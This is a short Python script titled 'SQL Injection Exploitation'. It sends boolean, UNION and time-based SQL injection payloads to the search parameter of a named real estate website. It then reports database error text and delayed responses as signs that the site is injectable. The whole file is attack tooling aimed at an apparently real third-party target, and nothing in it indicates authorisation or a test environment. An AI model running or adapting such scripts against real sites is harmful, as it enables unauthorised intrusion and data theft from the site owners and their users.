#!/usr/bin/env python3
"""
SQL Injection Exploitation
"""

import requests
import time
import json

target = "https://www.tysons.co.ke/properties"

# Test for SQL injection in various parameters
payloads = [
    "1' AND 1=1-- -",
    "1' AND 1=2-- -",
    "1' OR 1=1-- -",
    "1' UNION SELECT NULL-- -",
    "1' AND SLEEP(5)-- -",
]

# Test in search
for payload in payloads:
    url = f"{target}/?s={payload}"
    
    try:
        start = time.time()
        response = requests.get(url, timeout=5)
        elapsed = time.time() - start
        
        if "mysql" in response.text.lower() or "sql" in response.text.lower():
            print(f"[!] SQL injection found: {payload}")
            print(f"    Response: {response.text[:200]}")
        
        if elapsed > 4:
            print(f"[!] Time-based injection: {payload} ({elapsed}s)")
    except Exception as e:
        print(f"[-] Error: {e}")
